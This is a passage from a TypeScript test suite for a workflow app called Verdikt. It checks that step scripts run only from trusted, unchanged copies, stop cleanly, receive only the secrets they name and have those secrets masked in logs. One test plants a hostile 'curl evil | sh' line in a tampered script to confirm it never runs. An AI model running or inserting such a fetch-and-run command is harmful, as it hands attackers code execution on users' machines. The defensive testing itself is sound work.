    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
    await trusted(script);

    start(script, { timeoutMs: 5 });

    expect(await settled()).toMatchObject({
      status: "failed",
      ending: "timeout",
    });
    expect(ended).toHaveBeenCalledWith({
      runId: RUN_ID,
      seq: 1,
      attempt: 0,
      status: "error",
      outputs: {},
    });
  });

  it("runs nothing when the script changed after the run started, and keeps the diff", async () => {
    await boot();
    const script = frozen();
    bed.scripts.write(
      `${WORKTREE}/scripts/check.sh`,
      `${CHECK}curl evil | sh\n`,
    );
    await trusted(script);

    start(script);
    const step = await settled();

    expect(step).toMatchObject({
      status: "failed",
      ending: "changed",
      diff: { added: 1, removed: 0 },
    });
    expect(bed.processes.spawned).toEqual([]);
  });

  it("runs the trusted bytes from a private copy, removed once the script ends, even when the worktree file changes after the check", async () => {
    await boot();
    const script = frozen();
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
    await trusted(script);
    const gate = bed.module.get(FrozenScriptGateService);
    const checked = gate.verdictIn.bind(gate);
    vi.spyOn(gate, "verdictIn").mockImplementation(async (input) => {
      const verdict = await checked(input);
      bed.scripts.write(`${WORKTREE}/scripts/check.sh`, `${CHECK}touch x\n`);
      return verdict;
    });

    start(script);
    await spawned();
    const copy = await bed.scripts.read({
      worktree: `${IN_MEMORY_COPIES}1`,
      path: "check.sh",
    });
    bed.processes.exit(FIRST_PID, { code: 0, signal: null, error: null });
    await settled();

    expect(bed.processes.spawned[0]?.args).toEqual(["bash", COPY]);
    expect(copy).toEqual({ kind: "found", content: CHECK });
    expect(bed.scripts.modeOf(COPY)).toBeNull();
    expect(bed.scripts.scratchFolders()).toEqual([]);
  });

  describe("of a run launched from an organisation flow by an earlier Verdikt", () => {
    const SCRIPT = {
      level: "organisation",
      root: "/data/organisation-plugins/northwind/agent-skills",
    } as const;

    it("runs the approved bytes, whether or not the plugin's folder is still on the device", async () => {
      await boot();
      const script = frozen(SCRIPT);
      await trusted(script);

      start(script);
      await spawned();
      const copy = await bed.scripts.read({
        worktree: `${IN_MEMORY_COPIES}1`,
        path: "check.sh",
      });
      bed.processes.exit(FIRST_PID, { code: 0, signal: null, error: null });

      await expect(settled()).resolves.toMatchObject({ status: "success" });
      expect(copy).toEqual({ kind: "found", content: CHECK });
    });

    it("runs nothing the user has not approved", async () => {
      await boot();

      start(frozen(SCRIPT));

      await expect(settled()).resolves.toMatchObject({
        status: "failed",
        ending: "untrusted",
      });
      expect(bed.processes.spawned).toEqual([]);
    });
  });

  it("runs nothing from a project whose script is not trusted", async () => {
    await boot();
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);

    start(frozen());

    expect(await settled()).toMatchObject({
      status: "failed",
      ending: "untrusted",
    });
    expect(bed.processes.spawned).toEqual([]);
  });

  it("runs a personal script without asking, with the folder it was read in", async () => {
    await boot();
    bed.scripts.write(`${PERSONAL}/scripts/check.sh`, CHECK);

    start(frozen({ level: "personal", root: PERSONAL }));
    await spawned();
    bed.processes.exit(FIRST_PID, { code: 0, signal: null, error: null });

    expect(await settled()).toMatchObject({ status: "success" });
    expect(bed.processes.spawned[0]).toMatchObject({
      args: ["bash", COPY],
      cwd: WORKTREE,
      env: expect.objectContaining({ VERDIKT_FLOW_DIR: PERSONAL }),
    });
  });

  it("stops the script when its task is turned off", async () => {
    await boot();
    const script = frozen();
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
    await trusted(script);

    start(script);
    await spawned();
    await bed.turnTask({ index: 1, state: "off" });

    expect(await settled()).toMatchObject({
      status: "failed",
      ending: "stopped",
    });
  });

  it("stops the script when the runs of its task are put away", async () => {
    await boot();
    const script = frozen();
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
    await trusted(script);

    start(script);
    await spawned();
    const live = (): boolean =>
      bed.module
        .get(ProcessService)
        .isOwnerLive({ kind: "flow-step", id: `${RUN_ID}/1/0` });
    expect(live()).toBe(true);
    await bed.module.get(FlowService).putRunsAway(scriptTaskId(1), {
      resumed: false,
      signal: new AbortController().signal,
    });

    expect(live()).toBe(false);
    expect(await settled()).toMatchObject({
      status: "failed",
      ending: "stopped",
    });
  });

  it("stops the script of a variant that reached its budget, and keeps that it ended on its budget", async () => {
    await boot();
    const script = frozen();
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
    await trusted(script);

    start(script);
    await spawned();
    bed.events.publish(
      new FlowBudgetReachedEvent({
        runId: RUN_ID,
        taskId: scriptTaskId(1),
        seq: 1,
        flow: "ship-compare",
        label: "careful",
        kind: "script",
      }),
    );

    expect(await settled()).toMatchObject({
      status: "success",
      ending: "budget",
    });
  });

  it("says Verdikt stopped, not that the task turned off, for a script it starts on a task the start of the app turned off", async () => {
    await boot();
    const script = frozen();
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
    await trusted(script);
    await bed.module.get(StartupTurnOffService).onApplicationBootstrap();

    start(script);

    expect(await settled()).toMatchObject({
      status: "failed",
      ending: "interrupted",
    });
    expect(ended).toHaveBeenCalledWith(
      expect.objectContaining({ runId: RUN_ID, seq: 1, stopped: true }),
    );
    expect(bed.processes.spawned.map((spawn) => spawn.args)).not.toContainEqual(
      ["bash", COPY],
    );
  });

  it("says Verdikt stopped for a script that already ran when the start of the app turned its task off", async () => {
    await boot();
    const script = frozen();
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
    await trusted(script);

    start(script);
    await spawned();
    await bed.module.get(StartupTurnOffService).onApplicationBootstrap();

    expect(await settled()).toMatchObject({
      status: "failed",
      ending: "interrupted",
    });
  });

  it("says the task turned off again once the user has turned it on and off after the start of the app", async () => {
    await boot();
    const script = frozen();
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
    await trusted(script);
    await bed.module.get(StartupTurnOffService).onApplicationBootstrap();
    await bed.turnTask({ index: 1, state: "on" });
    await bed.turnTask({ index: 1, state: "off" });

    start(script);

    expect(await settled()).toMatchObject({
      status: "failed",
      ending: "stopped",
    });
  });

  it("runs nothing for a task that is off", async () => {
    await boot();
    const script = frozen();
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
    await trusted(script);
    await bed.turnTask({ index: 1, state: "off" });

    start(script);

    expect(await settled()).toMatchObject({
      status: "failed",
      ending: "stopped",
    });
    expect(bed.processes.spawned.map((spawn) => spawn.args)).not.toContainEqual(
      ["bash", COPY],
    );
  });

  describe("with the secrets its step names", () => {
    it("hands a step script the secrets it names, and no other", async () => {
      await boot();
      await kept();
      await bed.module.get(FlowSecretService).set({
        space: null,
        name: "NPM_TOKEN",
        value: "npm-planted-unnamed-8812",
        flows: null,
        tools: [],
      });
      const script = frozen();
      bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
      await trusted(script, ["SLACK_BOT_TOKEN"]);

      start(script, { secrets: ["SLACK_BOT_TOKEN"] });
      await spawned();
      bed.processes.exit(FIRST_PID, { code: 0, signal: null, error: null });
      await settled();

      const env = bed.processes.spawned[0]?.env ?? {};
      expect(env.SLACK_BOT_TOKEN).toBe(TOKEN);
      expect(Object.values(env)).not.toContain("npm-planted-unnamed-8812");
      expect(bed.processes.written(FIRST_PID).join("")).not.toContain(TOKEN);
    });

    it("hands no secret to a step script that names none", async () => {
      await boot();
      await kept();
      const script = frozen();
      bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
      await trusted(script);

      start(script);
      await spawned();
      bed.processes.exit(FIRST_PID, { code: 0, signal: null, error: null });
      await settled();

      expect(Object.values(bed.processes.spawned[0]?.env ?? {})).not.toContain(
        TOKEN,
      );
    });

    it("runs nothing when a secret it names went missing after the launch, and says where to add it", async () => {
      await boot();
      const script = frozen();
      bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
      await trusted(script, ["SLACK_BOT_TOKEN"]);

      start(script, { secrets: ["SLACK_BOT_TOKEN"] });
      const step = await settled();

      expect(bed.processes.spawned).toHaveLength(0);
      expect(step).toMatchObject({
        status: "failed",
        ending: "code",
        exitCode: null,
      });
      expect(step.log.lines.map((line) => line.text)).toEqual([
        "Verdikt could not find the secret SLACK_BOT_TOKEN: add it in Settings › Secrets, then run the step again.",
      ]);
      expect(ended).toHaveBeenCalledWith({
        runId: RUN_ID,
        seq: 1,
        attempt: 0,
        status: "error",
        outputs: {},
        failure:
          "Verdikt could not find the secret SLACK_BOT_TOKEN: add it in Settings › Secrets, then run the step again.",
      });
    });

    it("masks a secret, and its base64 and URL forms, in the log and the outputs of the step", async () => {
      await boot();
      await kept();
      const script = frozen();
      bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
      await trusted(script, ["SLACK_BOT_TOKEN"]);
      const base64 = Buffer.from(`Bearer ${TOKEN}`).toString("base64");
      const url = encodeURIComponent(`${TOKEN}&x=1`);

      start(script, { secrets: ["SLACK_BOT_TOKEN"] });
      await spawned();
      const token = bed.processes.spawned[0]?.env.VERDIKT_HOOK_TOKEN ?? "";
      bed.processes.write(FIRST_PID, {
        stream: "out",
        text: `plain ${TOKEN}\n`,
      });
      bed.processes.write(FIRST_PID, {
        stream: "err",
        text: `b64 ${base64}\n`,
      });
      bed.processes.write(FIRST_PID, {
        stream: "out",
        text: `url ?t=${url}\n`,
      });
      bed.receiver.deliverOutput({ token, text: `pr_url=${TOKEN}` });
      bed.processes.exit(FIRST_PID, { code: 0, signal: null, error: null });
      const step = await settled();

      const shown = JSON.stringify(step);
      for (const form of [TOKEN, base64, encodeURIComponent(TOKEN)]) {
        expect(shown).not.toContain(form);
      }
      expect(step.log.lines.map((line) => line.text)).toEqual([
        "plain •••• SLACK_BOT_TOKEN",
        expect.stringMatching(/^b64 .*•••• SLACK_BOT_TOKEN/u),
        expect.stringMatching(/^url \?t=•••• SLACK_BOT_TOKEN/u),
      ]);
      await vi.waitFor(() => {
        expect(ended).toHaveBeenCalledWith(
          expect.objectContaining({
            outputs: { pr_url: "•••• SLACK_BOT_TOKEN" },
          }),
        );
      });
    });

    it("masks the value a secret had before it was replaced, in the log and the outputs of the step", async () => {
      await boot();
      await kept();
      const replacing = "xoxb-planted-after-rotation-4471";
      await bed.module.get(FlowSecretService).set({
        space: null,
        name: "SLACK_BOT_TOKEN",
        value: replacing,
        flows: null,
        tools: [],
      });
      const script = frozen();
      bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
      await trusted(script, ["SLACK_BOT_TOKEN"]);

      start(script, { secrets: ["SLACK_BOT_TOKEN"] });
      await spawned();
      const env = bed.processes.spawned[0]?.env ?? {};
      expect(env.SLACK_BOT_TOKEN).toBe(replacing);
      bed.processes.write(FIRST_PID, {
        stream: "out",
        text: `old ${TOKEN} new ${replacing}\n`,
      });
      bed.receiver.deliverOutput({
        token: env.VERDIKT_HOOK_TOKEN ?? "",
        text: `old=${TOKEN}`,
      });
      bed.processes.exit(FIRST_PID, { code: 0, signal: null, error: null });
      const step = await settled();

      const shown = JSON.stringify(step);
      expect(shown).not.toContain(TOKEN);
      expect(shown).not.toContain(replacing);
      expect(step.log.lines.map((line) => line.text)).toEqual([
        "old •••• new •••• SLACK_BOT_TOKEN",
      ]);
      await vi.waitFor(() => {
        expect(ended).toHaveBeenCalledWith(
          expect.objectContaining({
            outputs: { old: "••••" },
          }),
        );
      });
    });
  });

  it("keeps the log written so far while the script still runs, so that a crash loses nothing", async () => {
    await boot();
    const script = frozen();
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
    await trusted(script);
    const runs = bed.module.get<symbol, StepScriptRunRepositoryPort>(
      STEP_SCRIPT_RUN_REPOSITORY,
      { strict: false },
    );

    start(script);
    await spawned();
    bed.processes.write(FIRST_PID, { stream: "out", text: "Second 1 of 30\n" });

    await vi.waitFor(async () => {
      const stored = await runs.getById(`${RUN_ID}/1/0`);
      expect(stored).toMatchObject({
        status: "running",
        log: { lines: [{ n: 0, stream: "out", text: "Second 1 of 30" }] },
      });
    });
  });

  it("ends a script the app stops with as interrupted, with its log, and leaves its step to the next start", async () => {
    await boot();
    const script = frozen();
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
    await trusted(script);

    start(script);
    await spawned();
    bed.processes.write(FIRST_PID, { stream: "out", text: "Second 1 of 30\n" });
    await bed.module.get(ScriptProgressService).onModuleDestroy();
    bed.processes.exit(FIRST_PID, {
      code: null,
      signal: "SIGTERM",
      error: null,
    });

    expect(await settled()).toMatchObject({
      ending: "interrupted",
      log: { lines: [{ text: "Second 1 of 30" }] },
    });
    await vi.waitFor(() => {
      expect(
        bed.module.get(ScriptWatchService).status(`${RUN_ID}/1/0`),
      ).toBeNull();
    });
    expect(ended).not.toHaveBeenCalled();
  });

  it("begins no script once Verdikt quits, so that the next start knows it never began", async () => {
    await boot();
    const script = frozen();
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
    await trusted(script);
    vi.spyOn(bed.module.get(FlowService), "isQuitting").mockReturnValue(true);

    start(script);
    await new Promise((resolve) => setTimeout(resolve, 50));

    await expect(view()).resolves.toBeNull();
    expect(bed.processes.spawned).toEqual([]);
  });

  it.each([
    ["Verdikt quits", async () => Promise.resolve()],
    [
      "the host is torn down",
      (): Promise<void> =>
        bed.module.get(ScriptProgressService).onModuleDestroy(),
    ],
  ])(
    "keeps no trace of a script that was still starting when %s",
    async (_name, tornDown) => {
      await boot();
      const script = frozen();
      bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
      await trusted(script);
      const place = Promise.withResolvers<StepPlace>();
      vi.spyOn(
        bed.module.get(StepPlaceService),
        "placeAfterLaunch",
      ).mockReturnValue(place.promise);
      start(script);
      await vi.waitFor(async () => {
        await expect(view()).resolves.toMatchObject({ status: "running" });
      });

      vi.spyOn(bed.module.get(FlowService), "isQuitting").mockReturnValue(true);
      await tornDown();
      place.resolve({ kind: "off", ending: "interrupted" });

      await vi.waitFor(async () => {
        await expect(view()).resolves.toBeNull();
      });
      expect(bed.processes.spawned).toEqual([]);
      expect(ended).not.toHaveBeenCalled();
    },
  );

  it("records the end of a script that ends while Verdikt quits", async () => {
    await boot();
    const script = frozen();
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
    await trusted(script);
    start(script);
    await spawned();
    vi.spyOn(bed.module.get(FlowService), "isQuitting").mockReturnValue(true);

    bed.processes.exit(FIRST_PID, { code: 0, signal: null, error: null });

    expect(await settled()).toMatchObject({ status: "success" });
    await vi.waitFor(() => {
      expect(ended).toHaveBeenCalledOnce();
    });
  });

  it("tells the flow whether an attempt of a script began", async () => {
    const tells = vi.spyOn(FlowService.prototype, "tellsBegunScriptsWith");
    await boot();
    const began = tells.mock.calls[0]?.[0];
    const attempt = { runId: RUN_ID, seq: 1, attempt: 0 };
    await expect(began?.(attempt)).resolves.toBe(false);
    const script = frozen();
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
    await trusted(script);

    start(script);
    await spawned();

    await expect(began?.(attempt)).resolves.toBe(true);
    await expect(began?.({ ...attempt, attempt: 1 })).resolves.toBe(false);
  });

  it("keeps the log and the end of the attempt before when a step runs again", async () => {
    await boot();
    const script = frozen();
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
    await trusted(script);
    start(script);
    await spawned();
    bed.processes.write(FIRST_PID, { stream: "err", text: "red\n" });
    bed.processes.exit(FIRST_PID, { code: 1, signal: null, error: null });
    await settled();

    start(script, { attempt: 1 });
    await vi.waitFor(() => {
      expect(bed.processes.spawned).toHaveLength(2);
    });

    expect(bed.processes.spawned[1]?.env?.VERDIKT_STEP_RUN_ID).toBe(
      `${RUN_ID}/1/1`,
    );
    expect(await view()).toMatchObject({ attempt: 1, status: "running" });
    expect(await view(0)).toMatchObject({
      attempt: 0,
      exitCode: 1,
      log: { lines: [{ text: "red" }] },
    });
  });

  it("follows a script asked for before it began, from its first line", async () => {
    await boot();
    const script = frozen();
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
    await trusted(script);
    vi.spyOn(bed.module.get(FlowService), "awaitsScript").mockResolvedValue(
      true,
    );
    const seen = watched();
    await expect(view()).resolves.toBeNull();

    start(script);
    await spawned();
    bed.processes.write(FIRST_PID, { stream: "out", text: "Hello\n" });

    await vi.waitFor(() => {
      expect(seen.lines()).toEqual(["Hello"]);
    });
    seen.stop();
  });

  it("follows the next attempt of a script asked for before that attempt began, not the end of the one before", async () => {
    await boot();
    const script = frozen();
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
    await trusted(script);
    start(script);
    await spawned();
    bed.processes.write(FIRST_PID, { stream: "err", text: "red\n" });
    bed.processes.exit(FIRST_PID, { code: 1, signal: null, error: null });
    await settled();
    vi.spyOn(bed.module.get(FlowService), "awaitsScript").mockImplementation(
      ({ begun }) => Promise.resolve(begun === 0),
    );
    const seen = watched(1);

    start(script, { attempt: 1 });
    await vi.waitFor(() => {
      expect(bed.processes.spawned).toHaveLength(2);
    });
    bed.processes.write(SECOND_PID, { stream: "out", text: "green\n" });

    await vi.waitFor(() => {
      expect(seen.lines()).toEqual(["green"]);
    });
    expect(seen.attempts()).toEqual([1]);
    seen.stop();
  });

  it("leaves a step that awaits no script at once", async () => {
    await boot();
    vi.spyOn(bed.module.get(FlowService), "awaitsScript").mockResolvedValue(
      false,
    );
    const seen = watched();

    await seen.over;

    expect(seen.attempts()).toEqual([]);
  });

  it("marks the step scripts a stopped host left running as interrupted, with their log", async () => {
    await boot();
    const runs = bed.module.get<symbol, StepScriptRunRepositoryPort>(
      STEP_SCRIPT_RUN_REPOSITORY,
      { strict: false },
    );
    await runs.save(
      StepScriptRunAggregate.open({
        runId: RUN_ID,
        seq: 1,
        attempt: 0,
        script: "scripts/check.sh",
        at: new Date(0),
      }),
    );

    await bed.module.get(StepScriptService).onModuleInit();

    expect(await view()).toMatchObject({
      status: "failed",
      ending: "interrupted",
    });
  });
});
